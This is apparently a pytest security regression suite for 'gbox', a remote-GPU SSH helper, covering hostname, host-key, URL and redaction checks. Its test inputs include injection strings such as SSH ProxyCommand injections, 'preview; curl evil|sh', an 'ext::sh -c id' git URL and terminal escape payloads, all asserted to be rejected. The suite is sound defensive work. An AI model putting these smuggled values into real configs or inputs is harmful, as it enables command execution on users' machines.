"""Security regression tests for gbox."""

import hashlib
import hmac
import json
from pathlib import Path

import pytest

from gbox.config import BoxRecord, redact_secrets, validate_rex_channel
from gbox.net import verify_hmac_payload
from gbox.ssh_config import (
    format_cloudflared_ssh_block,
    format_colab_ssh_block,
    upsert_ssh_block,
    validate_hostname,
)


def test_validate_hostname_blocks_ssh_config_injection() -> None:
    assert validate_hostname("abc-123.trycloudflare.com", required_suffix=".trycloudflare.com") == "abc-123.trycloudflare.com"
    with pytest.raises(ValueError):
        validate_hostname("x\n  ProxyCommand /bin/sh -c evil")
    with pytest.raises(ValueError):
        validate_hostname("evil.example.com", required_suffix=".trycloudflare.com")
    with pytest.raises(ValueError):
        validate_hostname("-leading-dash.ts.net")


def test_hmac_payload_verification() -> None:
    secret = "super-secret-per-box-key"
    payload = {"ready": True, "ssh_cf": "abc-123.trycloudflare.com", "rex": "ssh"}
    canonical = json.dumps(payload, sort_keys=True, separators=(",", ":")).encode("utf-8")
    sig = hmac.new(secret.encode("utf-8"), canonical, hashlib.sha256).hexdigest()

    signed = {**payload, "sig": sig}
    assert verify_hmac_payload(signed, secret) is True
    # Tampered hostname must fail
    tampered = {**signed, "ssh_cf": "evil.trycloudflare.com"}
    assert verify_hmac_payload(tampered, secret) is False
    # Missing signature must fail
    assert verify_hmac_payload(payload, secret) is False


def test_proxycommand_quotes_paths_with_spaces_or_metachars() -> None:
    block = format_colab_ssh_block(
        name="mybox",
        colab_session="mybox",
        identity_file=Path("/Users/john doe/.ssh/id;evil"),
        colab_bin="/usr/local/bin/colab",
    )
    assert "'/Users/john doe/.ssh/id;evil'" in block
    assert "StrictHostKeyChecking accept-new" in block


def test_redact_secrets_strips_tailscale_keys() -> None:
    raw = "tailscale up --authkey=tskey-auth-k1234567890CNTRL-abcdef failed"
    redacted = redact_secrets(raw)
    assert "tskey-auth-k1234567890" not in redacted
    assert "tskey-[REDACTED]" in redacted


def test_redact_secrets_preserves_instructional_placeholder() -> None:
    instruction = "Run `gbox config set tailscale_auth_key tskey-auth-...`."
    assert redact_secrets(f"{instruction} Actual key: tskey-abcd1234") == (
        f"{instruction} Actual key: tskey-[REDACTED]"
    )


def test_validate_rex_channel_blocks_injection() -> None:
    assert validate_rex_channel("preview") == "preview"
    with pytest.raises(ValueError):
        validate_rex_channel("preview; curl evil|sh")


def test_box_record_rejects_leading_dash() -> None:
    with pytest.raises(ValueError):
        BoxRecord.from_dict(
            {
                "name": "ok",
                "provider": "colab",
                "accelerator": "T4",
                "transport": "colab",
                "ssh_host": "-oProxyCommand=evil",
            }
        )


def test_upsert_preserves_ssh_config_symlink(tmp_path: Path) -> None:
    real_cfg = tmp_path / "dotfiles_ssh_config"
    real_cfg.write_text("Host github.com\n  User git\n", encoding="utf-8")
    link_cfg = tmp_path / "config"
    link_cfg.symlink_to(real_cfg)

    block = format_cloudflared_ssh_block(
        name="box1",
        tunnel_hostname="abc-123.trycloudflare.com",
        identity_file=Path("/Users/test/.ssh/id_ed25519"),
        cloudflared_bin="/opt/homebrew/bin/cloudflared",
    )
    upsert_ssh_block("box1", block, ssh_config_path=link_cfg)

    assert link_cfg.is_symlink()
    assert "abc-123.trycloudflare.com" in real_cfg.read_text(encoding="utf-8")


def test_redact_secrets_strips_lightning_env_tokens(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("LIGHTNING_API_KEY", "lightning-secret-key-123456")
    monkeypatch.setenv("LIGHTNING_AUTH_TOKEN", "lightning-auth-token-123456")
    text = redact_secrets(
        "key=lightning-secret-key-123456 token=lightning-auth-token-123456"
    )
    assert "lightning-secret-key-123456" not in text
    assert "lightning-auth-token-123456" not in text
    assert text.count("[REDACTED]") == 2


def test_lightning_ssh_block_rejects_bad_paths_and_names() -> None:
    from gbox.ssh_config import format_lightning_ssh_block

    with pytest.raises(ValueError):
        format_lightning_ssh_block(
            name="box",
            studio_id="abc123",
            identity_file=Path('/tmp/key"\n  ProxyCommand id'),
        )
    with pytest.raises(ValueError):
        format_lightning_ssh_block(
            name="box\nHost evil",
            studio_id="abc123",
            identity_file=Path("/tmp/key"),
        )


def test_validate_ssh_host_key_and_pinning(tmp_path: Path) -> None:
    import base64
    import struct

    from gbox.ssh_config import pin_known_host, validate_ssh_host_key

    key_type = b"ssh-ed25519"
    # RFC 8032 section 7.1 TEST 1 public key
    ed_pub = bytes.fromhex("d75a980182b10ab7d54bfed3c964073a0ee172f3daa62325af021a68f707511a")
    blob = struct.pack(">I", len(key_type)) + key_type + struct.pack(">I", 32) + ed_pub
    valid_key = f"ssh-ed25519 {base64.b64encode(blob).decode('ascii')} root@vm"
    assert validate_ssh_host_key(valid_key) == f"ssh-ed25519 {base64.b64encode(blob).decode('ascii')}"

    with pytest.raises(ValueError):
        validate_ssh_host_key(valid_key + "\nevil.com ssh-ed25519 AAAA")
    with pytest.raises(ValueError):
        validate_ssh_host_key("ssh-rsa " + base64.b64encode(blob).decode("ascii"))
    with pytest.raises(ValueError):
        validate_ssh_host_key("ssh-dss " + base64.b64encode(blob).decode("ascii"))

    kh = tmp_path / "gbox_known_hosts"
    pin_known_host("abc-123.trycloudflare.com", valid_key, known_hosts=kh)
    assert kh.read_text(encoding="utf-8") == (
        f"abc-123.trycloudflare.com ssh-ed25519 {base64.b64encode(blob).decode('ascii')}\n"
    )
    assert (kh.stat().st_mode & 0o777) == 0o600

    block = format_cloudflared_ssh_block(
        name="box1",
        tunnel_hostname="abc-123.trycloudflare.com",
        identity_file=Path("/Users/test/.ssh/id_ed25519"),
        cloudflared_bin="/opt/homebrew/bin/cloudflared",
        known_hosts=kh,
        pinned_host_key=True,
    )
    assert "StrictHostKeyChecking yes" in block
    assert "UpdateHostKeys no" in block


def test_validate_rex_endpoint_blocks_unsafe_urls() -> None:
    from gbox.rex_client import validate_rex_endpoint

    assert validate_rex_endpoint("ssh://my-box-1") == "ssh://my-box-1"
    assert (
        validate_rex_endpoint("https://my-box.tail1234.ts.net", required_suffix=".ts.net")
        == "https://my-box.tail1234.ts.net"
    )
    for bad in (
        "http://my-box.tail1234.ts.net",
        "https://user:pass@my-box.tail1234.ts.net",
        "https://my-box.tail1234.ts.net/evil?x=1",
        "https://my-box.tail1234.ts.net#frag",
        "https://evil.example.com",
        "ssh://user@host",
        "ssh://host/path",
        "-oProxyCommand=evil",
        "https://my-box.tail1234.ts.net\nfoo",
    ):
        with pytest.raises(ValueError):
            validate_rex_endpoint(bad, required_suffix=".ts.net" if "example.com" in bad else None)


def test_validate_update_repo_url_and_pinning() -> None:
    from gbox.updater import build_install_target, validate_update_repo_url

    assert (
        build_install_target("git+https://github.com/Astexlabs/gbox.git", ref="v0.2.0")
        == "git+https://github.com/Astexlabs/gbox.git@v0.2.0"
    )
    for bad in (
        "http://github.com/Astexlabs/gbox.git",
        "file:///tmp/evil",
        "ext::sh -c id",
        "-oEvil",
        "git+https://user:pass@github.com/Astexlabs/gbox.git",
        "git+https://github.com/Astexlabs/gbox.git@bad/ref",
    ):
        with pytest.raises(ValueError):
            validate_update_repo_url(bad)


def test_ssh_config_escapes_percent_in_paths() -> None:
    block = format_cloudflared_ssh_block(
        name="box1",
        tunnel_hostname="abc-123.trycloudflare.com",
        identity_file=Path("/tmp/%h/id_ed25519"),
        cloudflared_bin="/opt/%u/cloudflared",
        known_hosts=Path("/tmp/%d/known_hosts"),
    )
    assert 'IdentityFile "/tmp/%%h/id_ed25519"' in block
    assert 'UserKnownHostsFile "/tmp/%%d/known_hosts"' in block
    assert "/opt/%%u/cloudflared access ssh --hostname %h" in block


def test_poll_ntfy_rejects_bad_topic_and_nan_hmac() -> None:
    from gbox.net import poll_ntfy_rendezvous

    with pytest.raises(ValueError):
        poll_ntfy_rendezvous("topic/../../admin")
    assert verify_hmac_payload({"ready": float("nan"), "sig": "0" * 64}, "secret") is False
    assert verify_hmac_payload({"ready": True, "sig": "NOTHEX"}, "secret") is False


def test_round2_ssh_key_and_known_hosts_hardening(tmp_path: Path) -> None:
    import base64
    import struct

    from gbox.ssh_config import pin_known_host, validate_ssh_host_key

    key_type = b"ssh-ed25519"
    ed_pub = bytes.fromhex("d75a980182b10ab7d54bfed3c964073a0ee172f3daa62325af021a68f707511a")
    valid_blob = struct.pack(">I", len(key_type)) + key_type + struct.pack(">I", 32) + ed_pub
    valid_b64 = base64.b64encode(valid_blob).decode("ascii")
    valid_key = f"ssh-ed25519 {valid_b64}"
    assert validate_ssh_host_key(valid_key) == valid_key

    # Trailing garbage, short ed25519, non-canonical base64 padding, weak rsa
    short_blob = struct.pack(">I", len(key_type)) + key_type + (b"\x00" * 17)
    with pytest.raises(ValueError):
        validate_ssh_host_key("ssh-ed25519 " + base64.b64encode(short_blob).decode("ascii"))
    with pytest.raises(ValueError):
        validate_ssh_host_key("ssh-ed25519 " + base64.b64encode(valid_blob + b"\x00").decode("ascii"))
    raw_b64 = list(valid_b64)
    if raw_b64[-1] == "=":
        raw_b64[-3] = "B"
        with pytest.raises(ValueError):
            validate_ssh_host_key("ssh-ed25519 " + "".join(raw_b64))
    weak_rsa = (
        struct.pack(">I", 7) + b"ssh-rsa"
        + struct.pack(">I", 3) + b"\x01\x00\x01"
        + struct.pack(">I", 64) + (b"\x01" * 64)
    )
    with pytest.raises(ValueError):
        validate_ssh_host_key("ssh-rsa " + base64.b64encode(weak_rsa).decode("ascii"))

    # pin_known_host strips wildcard/trailing-dot/port matches, preserves @revoked/@cert-authority,
    # honors negation, and places pinned key first
    kh = tmp_path / "gbox_known_hosts"
    kh.write_text(
        "@revoked bad.trycloudflare.com ssh-ed25519 AAAA\n"
        "!abc-123.trycloudflare.com,*.trycloudflare.com ssh-ed25519 EEEE\n"
        "*.trycloudflare.com ssh-ed25519 BBBB\n"
        "[abc-123.trycloudflare.com]:22 ssh-ed25519 FFFF\n"
        "abc-123.trycloudflare.com. ssh-ed25519 CCCC\n"
        "other.example.com ssh-ed25519 DDDD\n",
        encoding="utf-8",
    )
    pin_known_host("abc-123.trycloudflare.com", valid_key, known_hosts=kh)
    lines = kh.read_text(encoding="utf-8").splitlines()
    assert lines == [
        f"abc-123.trycloudflare.com {valid_key}",
        "@revoked bad.trycloudflare.com ssh-ed25519 AAAA",
        "!abc-123.trycloudflare.com,*.trycloudflare.com ssh-ed25519 EEEE",
        "other.example.com ssh-ed25519 DDDD",
    ]

    # upsert_ssh_block preserves global directives at top while placing Host box1 above Host *
    cfg_path = tmp_path / "config"
    cfg_path.write_text(
        "Include ~/.ssh/config.d/*\n\nHost *\n  StrictHostKeyChecking no\n",
        encoding="utf-8",
    )
    block = format_cloudflared_ssh_block(
        name="box1",
        tunnel_hostname="abc-123.trycloudflare.com",
        identity_file=Path("/Users/test/.ssh/id_ed25519"),
        cloudflared_bin="/opt/homebrew/bin/cloudflared",
        known_hosts=kh,
        pinned_host_key=True,
    )
    upsert_ssh_block("box1", block, ssh_config_path=cfg_path)
    cfg_text = cfg_path.read_text(encoding="utf-8")
    assert cfg_text.index("Include ~/.ssh/config.d/*") < cfg_text.index("Host box1") < cfg_text.index("Host *")

    # _block_pattern must not collide with prefix-matching box names
    from gbox.ssh_config import remove_ssh_block

    cfg_prefix = tmp_path / "config_prefix"
    cfg_prefix.write_text(
        "# BEGIN gbox:foo-bar\nHost foo-bar\n# END gbox:foo-bar\n",
        encoding="utf-8",
    )
    assert remove_ssh_block("foo", ssh_config_path=cfg_prefix) is False
    assert "# END gbox:foo-bar" in cfg_prefix.read_text(encoding="utf-8")

    # Rejects trailing backslash and ${ENV} in quoted SSH path
    with pytest.raises(ValueError):
        format_cloudflared_ssh_block(
            name="box1",
            tunnel_hostname="abc-123.trycloudflare.com",
            identity_file=Path("/tmp/bad\\"),
            cloudflared_bin="/opt/homebrew/bin/cloudflared",
        )
    with pytest.raises(ValueError):
        format_cloudflared_ssh_block(
            name="box1",
            tunnel_hostname="abc-123.trycloudflare.com",
            identity_file=Path("/tmp/${HOME}/id_ed25519"),
            cloudflared_bin="/opt/homebrew/bin/cloudflared",
        )


def test_round2_updater_url_and_redaction_and_recursion() -> None:
    from gbox import bootstrap, net, rex_client, updater

    # @ userinfo bypass must be rejected
    for bad in (
        "git+https://user:pass@evil.com/repo.git",
        "git+https://user@evil.com/repo.git",
        "https://user:80@evil.com/repo.git",
        "git+https://github.com/org/repo.git@a..b",
        "git+https://github.com/org/repo.git\u202e",
    ):
        with pytest.raises(ValueError):
            updater.validate_update_repo_url(bad)

    # Exact secret redaction before TSKEY_RE prevents tail leakage
    import os
    old = os.environ.get("GBOX_TS_AUTHKEY")
    os.environ["GBOX_TS_AUTHKEY"] = "tskey-auth-12345678.secretTAIL99"
    try:
        out = redact_secrets("failed: tskey-auth-12345678.secretTAIL99!")
        assert "secretTAIL99" not in out
        assert "[REDACTED]" in out
    finally:
        if old is None:
            os.environ.pop("GBOX_TS_AUTHKEY", None)
        else:
            os.environ["GBOX_TS_AUTHKEY"] = old

    # Deeply nested JSON / dict must not crash with RecursionError
    d: dict = {}
    cur = d
    for _ in range(1500):
        nxt: dict = {}
        cur["a"] = nxt
        cur = nxt
    d["sig"] = "0" * 64
    assert net.verify_hmac_payload(d, "secret") is False

    # bootstrap rejects authorized_keys option injection and bad ntfy topic, accepts 40-char name + -rex
    with pytest.raises(ValueError):
        bootstrap.build_colab_bootstrap_script(
            box_name="box1",
            ssh_pubkey='command="id" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAITest user@host',
        )
    with pytest.raises(ValueError):
        bootstrap.build_kaggle_bootstrap_script(
            box_name="box1",
            ssh_pubkey="ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB user@host",
            transport="cloudflared",
            ntfy_topic="bad/topic",
        )
    long_name = "a" * 40
    script = bootstrap.build_colab_bootstrap_script(
        box_name=long_name,
        ssh_pubkey="ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB user@host",
        tailscale_hostname=f"{long_name}-rex",
    )
    compile(script, "<colab_long>", "exec")
    assert "NamedTemporaryFile" in script

    # rex_client rejects uppercase SSH mismatch, leading-zero ports, double dots, unsafe labels
    with pytest.raises(ValueError):
        rex_client.validate_rex_endpoint("https://foo.ts.net:00443")
    with pytest.raises(ValueError):
        rex_client.validate_rex_endpoint("https://foo.ts.net:")
    with pytest.raises(ValueError):
        rex_client.validate_rex_endpoint("https://foo.ts.net..")
    with pytest.raises(ValueError):
        rex_client.validate_rex_endpoint("ssh://foo:22")
    assert rex_client.unregister_host("-rf") is False
    assert rex_client.check_hosts(["-o"]) == {}


def test_round3_edge_cases(tmp_path: Path) -> None:
    import base64
    import os
    import struct

    from gbox import cli, config, updater
    from gbox.ssh_config import validate_ssh_host_key

    # Trailing newline before dot bypass must be rejected
    with pytest.raises(ValueError):
        validate_hostname("evil.com\n.")
    with pytest.raises(ValueError):
        validate_hostname("evil.com\n..")

    # Invalid Ed25519 (all-zeros, identity, >= p), off-curve ECDSA, non-minimal RSA mpint, huge RSA e
    for bad_pub in (b"\x00" * 32, b"\x01" + b"\x00" * 31, b"\xff" * 32):
        blob = struct.pack(">I", 11) + b"ssh-ed25519" + struct.pack(">I", 32) + bad_pub
        with pytest.raises(ValueError):
            validate_ssh_host_key("ssh-ed25519 " + base64.b64encode(blob).decode("ascii"))
    off_curve = (
        struct.pack(">I", 19) + b"ecdsa-sha2-nistp256"
        + struct.pack(">I", 8) + b"nistp256"
        + struct.pack(">I", 65) + (b"\x04" + b"\x00" * 64)
    )
    with pytest.raises(ValueError):
        validate_ssh_host_key("ecdsa-sha2-nistp256 " + base64.b64encode(off_curve).decode("ascii"))
    non_minimal_rsa = (
        struct.pack(">I", 7) + b"ssh-rsa"
        + struct.pack(">I", 4) + b"\x00\x01\x00\x01"
        + struct.pack(">I", 257) + (b"\x00\x80" + b"\x00" * 254 + b"\x01")
    )
    with pytest.raises(ValueError):
        validate_ssh_host_key("ssh-rsa " + base64.b64encode(non_minimal_rsa).decode("ascii"))

    # _file_lock must refuse symlinked lockfiles (O_NOFOLLOW)
    if hasattr(os, "O_NOFOLLOW"):
        real_target = tmp_path / "target"
        real_target.write_text("x", encoding="utf-8")
        sym_lock = tmp_path / "test.lock"
        sym_lock.symlink_to(real_target)
        with pytest.raises(OSError):
            with config._file_lock(sym_lock):
                pass

    # ANSI/C1/OSC/DCS payload stripping
    assert cli._ANSI_CTRL_RE.sub("", "\x1b]52;c;ZXZpbA==\x07hello") == "hello"
    assert cli._ANSI_CTRL_RE.sub("", "\x1b]0;FAKE TITLE\x1b\\hello") == "hello"
    assert cli._ANSI_CTRL_RE.sub("", "\x1bP+q544e\x1b\\hello") == "hello"
    assert cli._ANSI_CTRL_RE.sub("", "\x9b31mred\x9b0m\x85") == "red"
    assert cli._ANSI_CTRL_RE.sub("", "\x9d0;FAKE\x9chi") == "hi"

    # updater stricter URL/ref validation
    for bad in (
        "git+https://host:/repo.git",
        "git+https://host:0443/repo.git",
        "https://host/repo\\evil",
        "git+https://github.com/org/repo.git@foo.lock",
    ):
        with pytest.raises(ValueError):
            updater.validate_update_repo_url(bad)
    assert (
        updater.build_install_target("https://github.com/Astexlabs/gbox.git", ref="v0.2.0")
        == "git+https://github.com/Astexlabs/gbox.git@v0.2.0"
    )


def test_round4_regressions(tmp_path: Path) -> None:
    import base64
    import struct
    import time

    from gbox import cli
    from gbox.ssh_config import _pattern_matches_host, validate_ssh_host_key

    # No exponential ReDoS on repeated wildcard patterns
    t0 = time.monotonic()
    assert _pattern_matches_host("a*" * 20 + "b", "a" * 200) is False
    assert (time.monotonic() - t0) < 0.05

    # Host= / Match= scopes must still be detected so gbox block lands before them
    cfg_eq = tmp_path / "config_eq"
    cfg_eq.write_text("AddKeysToAgent yes\nHost=*\n  User nobody\n", encoding="utf-8")
    block = format_cloudflared_ssh_block(
        name="box1",
        tunnel_hostname="abc-123.trycloudflare.com",
        identity_file=Path("/Users/test/.ssh/id_ed25519"),
        cloudflared_bin="/opt/homebrew/bin/cloudflared",
    )
    upsert_ssh_block("box1", block, ssh_config_path=cfg_eq)
    txt = cfg_eq.read_text(encoding="utf-8")
    assert txt.index("AddKeysToAgent yes") < txt.index("Host box1") < txt.index("Host=*")

    # Unterminated & mixed-ST ANSI handling preserves trailing text
    assert cli._ANSI_CTRL_RE.sub("", "ERR:\x1b]52;c;AAAA trailing message") == "ERR:52;c;AAAA trailing message"
    assert cli._ANSI_CTRL_RE.sub("", "\x1b]52;c;AAAA\x9cOK") == "OK"
    assert cli._ANSI_CTRL_RE.sub("", "\x9d52;c;AAAA\x1b\\OK") == "OK"
    assert cli._ANSI_MULTILINE_RE.sub("", "line1 \x1b]bad\nline2 REAL") == "line1 bad\nline2 REAL"

    # Unicode line separators, NBSP, and double dots rejected by validate_hostname
    for bad_host in ("evil.com\u2028", "evil.com\u2029", "\u2028evil.com", "evil.com\xa0", "evil.com.."):
        with pytest.raises(ValueError):
            validate_hostname(bad_host)

    # Ed25519 order-2 torsion (p - 1) and off-curve y=2 rejected
    p = (1 << 255) - 19
    for bad_y in (p - 1, 2):
        blob = struct.pack(">I", 11) + b"ssh-ed25519" + struct.pack(">I", 32) + bad_y.to_bytes(32, "little")
        with pytest.raises(ValueError):
            validate_ssh_host_key("ssh-ed25519 " + base64.b64encode(blob).decode("ascii"))


def test_round5_regressions(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    import urllib.request

    from gbox import cli, config, net, rex_client, updater
    from gbox.providers import lightning

    # ANSI stripping runs before secret redaction so embedded escapes cannot bypass redaction
    assert "secretvalue" not in config.redact_secrets(
        cli._ANSI_CTRL_RE.sub("", "tskey-auth-\x1b[31msecretvalue")
    )

    # _finite_num rejects bools, NaN, Inf, and non-numbers
    assert cli._finite_num(True) is None
    assert cli._finite_num(float("nan")) is None
    assert cli._finite_num(float("inf")) is None
    assert cli._finite_num(42) == 42.0
    assert lightning._finite_num(False) is None
    assert lightning._finite_num(float("-inf")) is None

    # Leading-space dashes and C1 control chars rejected
    with pytest.raises(ValueError):
        config.BoxRecord.from_dict(
            {"name": " -bad", "provider": "colab", "accelerator": "T4", "transport": "colab-ssh", "ssh_host": "ok"}
        )
    with pytest.raises(ValueError):
        config.BoxRecord.from_dict(
            {"name": "ok", "provider": "colab", "accelerator": "T4", "transport": "colab-ssh", "ssh_host": "bad\x85host"}
        )
    ok, _ = net.probe_ssh(" -oProxyCommand=id")
    assert ok is False

    # Bare query/fragment rejected in Rex endpoints; icon rejects leading-space dash
    with pytest.raises(ValueError):
        rex_client.validate_rex_endpoint("ssh://box1?")
    with pytest.raises(ValueError):
        rex_client.validate_rex_endpoint("ssh://box1#")
    with pytest.raises(ValueError):
        rex_client.register_host("box1", ["ssh://box1"], icon=" -bad")

    # Hostname suffix checks respect label boundaries
    assert validate_hostname("a.trycloudflare.com", required_suffix=".trycloudflare.com") == "a.trycloudflare.com"
    with pytest.raises(ValueError):
        validate_hostname("eviltrycloudflare.com", required_suffix="trycloudflare.com")
    with pytest.raises(ValueError):
        validate_hostname("trycloudflare.com", required_suffix=".trycloudflare.com")

    # Inserting a second gbox SSH block does not split an existing gbox block
    cfg_path = tmp_path / "ssh_config"
    b1 = format_cloudflared_ssh_block(
        name="box1",
        tunnel_hostname="a.trycloudflare.com",
        identity_file=Path("/Users/test/.ssh/id_ed25519"),
        cloudflared_bin="/opt/homebrew/bin/cloudflared",
    )
    b2 = format_cloudflared_ssh_block(
        name="box2",
        tunnel_hostname="b.trycloudflare.com",
        identity_file=Path("/Users/test/.ssh/id_ed25519"),
        cloudflared_bin="/opt/homebrew/bin/cloudflared",
    )
    upsert_ssh_block("box1", b1, ssh_config_path=cfg_path)
    upsert_ssh_block("box2", b2, ssh_config_path=cfg_path)
    rendered = cfg_path.read_text(encoding="utf-8")
    assert rendered.index("# BEGIN gbox:box2") < rendered.index("# END gbox:box2") < rendered.index("# BEGIN gbox:box1")

    # Relative HTTPS redirect resolves cleanly; non-finite/bool last_check forces check
    redir = updater._HttpsOnlyRedirect()
    req = urllib.request.Request("https://example.com/a/b")
    out = redir.redirect_request(req, None, 302, "Found", {}, "/c")
    assert out is not None and out.full_url == "https://example.com/c"
    monkeypatch.setattr(updater, "update_disabled", lambda: False)
    state = tmp_path / "update.json"
    state.write_text('{"last_check": true}', encoding="utf-8")
    assert updater.should_check(now=1000.0, state_file=state) is True

    # Lightning 403 matching uses word boundary
    assert lightning._is_permission_denied("HTTP 403 Forbidden") is True
    assert lightning._is_permission_denied("studio id 14032 not found") is False
